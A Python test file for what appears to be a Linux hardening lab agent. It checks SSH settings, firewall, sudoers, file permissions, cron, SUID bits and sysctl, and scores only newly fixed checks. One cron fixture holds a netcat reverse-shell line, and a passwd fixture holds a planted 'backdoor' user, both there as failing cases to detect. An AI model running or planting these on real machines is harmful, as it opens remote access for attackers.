import stat
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
AGENT_DIR = ROOT / "agent"
if str(AGENT_DIR) not in sys.path:
    sys.path.insert(0, str(AGENT_DIR))

import checks as checks_pkg  # noqa: E402
import runner  # noqa: E402
import scoring  # noqa: E402


def _write_file(base: Path, rel: str, content: str) -> Path:
    target = base / rel.lstrip("/")
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(content, encoding="utf-8")
    return target


def test_list_checks_sorted_by_order_index():
    loaded = checks_pkg.list_checks()
    assert len(loaded) == 10
    orders = [c.order_index for c in loaded]
    assert orders == list(range(1, 11))


def test_ssh_root_login(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_root_login")

    _write_file(tmp_path, "etc/ssh/sshd_config", "PermitRootLogin yes\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/ssh/sshd_config", "PermitRootLogin no\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_ssh_password_auth(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_password_auth")

    _write_file(tmp_path, "etc/ssh/sshd_config", "PasswordAuthentication yes\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/ssh/sshd_config", "PasswordAuthentication no\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_firewall_enabled(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "firewall_enabled")

    res_fail = chk.run(
        {
            "fs_root": str(tmp_path),
            "cmd_runner": lambda cmd: "Status: inactive" if cmd[0] == "ufw" else "",
        }
    )
    assert res_fail["passed"] is False

    res_pass = chk.run(
        {
            "fs_root": str(tmp_path),
            "cmd_runner": lambda cmd: "Status: active" if cmd[0] == "ufw" else "",
        }
    )
    assert res_pass["passed"] is True


def test_rogue_user_removed(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "rogue_user_removed")

    _write_file(
        tmp_path,
        "etc/passwd",
        "root:x:0:0:root:/root:/bin/bash\nbackdoor:x:1001:1001::/home/backdoor:/bin/sh\n",
    )
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_sudoers_secure_path(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "sudoers_secure_path")

    _write_file(tmp_path, "etc/sudoers", "# Defaults secure_path=\"/usr/bin\"\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(
        tmp_path,
        "etc/sudoers",
        'Defaults env_reset, secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n',
    )
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_world_writable_files(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "world_writable_files")
    f = _write_file(tmp_path, "etc/test.conf", "data\n")

    res_fail = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | 0o666},
        }
    )
    assert res_fail["passed"] is False

    res_pass = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | 0o644},
        }
    )
    assert res_pass["passed"] is True


def test_ssh_port_changed(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "ssh_port_changed")

    _write_file(tmp_path, "etc/ssh/sshd_config", "Port 22\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/ssh/sshd_config", "Port 2222\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_cron_clean(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "cron_clean")

    _write_file(tmp_path, "etc/crontab", "* * * * * root nc -e /bin/sh 10.0.0.1 4444\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "etc/crontab", "0 3 * * * root /usr/bin/apt-get update\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_suid_clean(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "suid_clean")
    f = _write_file(tmp_path, "tmp/evil", "bin\n")

    res_fail = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | stat.S_ISUID | 0o755},
        }
    )
    assert res_fail["passed"] is False

    res_pass = chk.run(
        {
            "fs_root": str(tmp_path),
            "mock_modes": {str(f): stat.S_IFREG | 0o755},
        }
    )
    assert res_pass["passed"] is True


def test_sysctl_hardening(tmp_path: Path):
    chk = checks_pkg.load_check(AGENT_DIR / "checks" / "sysctl_hardening")

    _write_file(tmp_path, "proc/sys/net/ipv4/ip_forward", "1\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "0\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is False

    _write_file(tmp_path, "proc/sys/net/ipv4/ip_forward", "0\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "2\n")
    assert chk.run({"fs_root": str(tmp_path)})["passed"] is True


def test_runner_executes_all_checks(tmp_path: Path):
    _write_file(
        tmp_path,
        "etc/ssh/sshd_config",
        "PermitRootLogin no\nPasswordAuthentication no\nPort 2222\n",
    )
    _write_file(tmp_path, "etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")
    _write_file(tmp_path, "etc/sudoers", 'Defaults secure_path="/usr/sbin:/usr/bin"\n')
    _write_file(tmp_path, "etc/crontab", "0 3 * * * root echo ok\n")
    _write_file(tmp_path, "proc/sys/net/ipv4/ip_forward", "0\n")
    _write_file(tmp_path, "proc/sys/kernel/randomize_va_space", "2\n")

    loaded = runner.load_checks(str(AGENT_DIR / "checks"))
    assert len(loaded) == 10

    mock_modes = {
        str(p): stat.S_IFREG | 0o644
        for p in tmp_path.rglob("*")
        if p.is_file()
    }
    ctx = {
        "fs_root": str(tmp_path),
        "mock_modes": mock_modes,
        "cmd_runner": lambda cmd: "Status: active" if cmd[0] == "ufw" else "",
    }
    results = runner.run_all(loaded, ctx)
    assert len(results) == 10
    assert all(r["passed"] is True for r in results)


def test_scoring_function():
    baseline = {
        "checks": {
            "ssh_root_login": False,
            "ssh_password_auth": True,
            "ssh_port_changed": False,
        }
    }
    results = [
        {"check_code": "ssh_root_login", "passed": True, "points": 10},
        {"check_code": "ssh_password_auth", "passed": True, "points": 10},
        {"check_code": "ssh_port_changed", "passed": True, "points": 20},
    ]
    # ssh_password_auth was already True at start -> ineligible -> 10 + 20 = 30
    assert scoring.compute_score(results, baseline) == 30
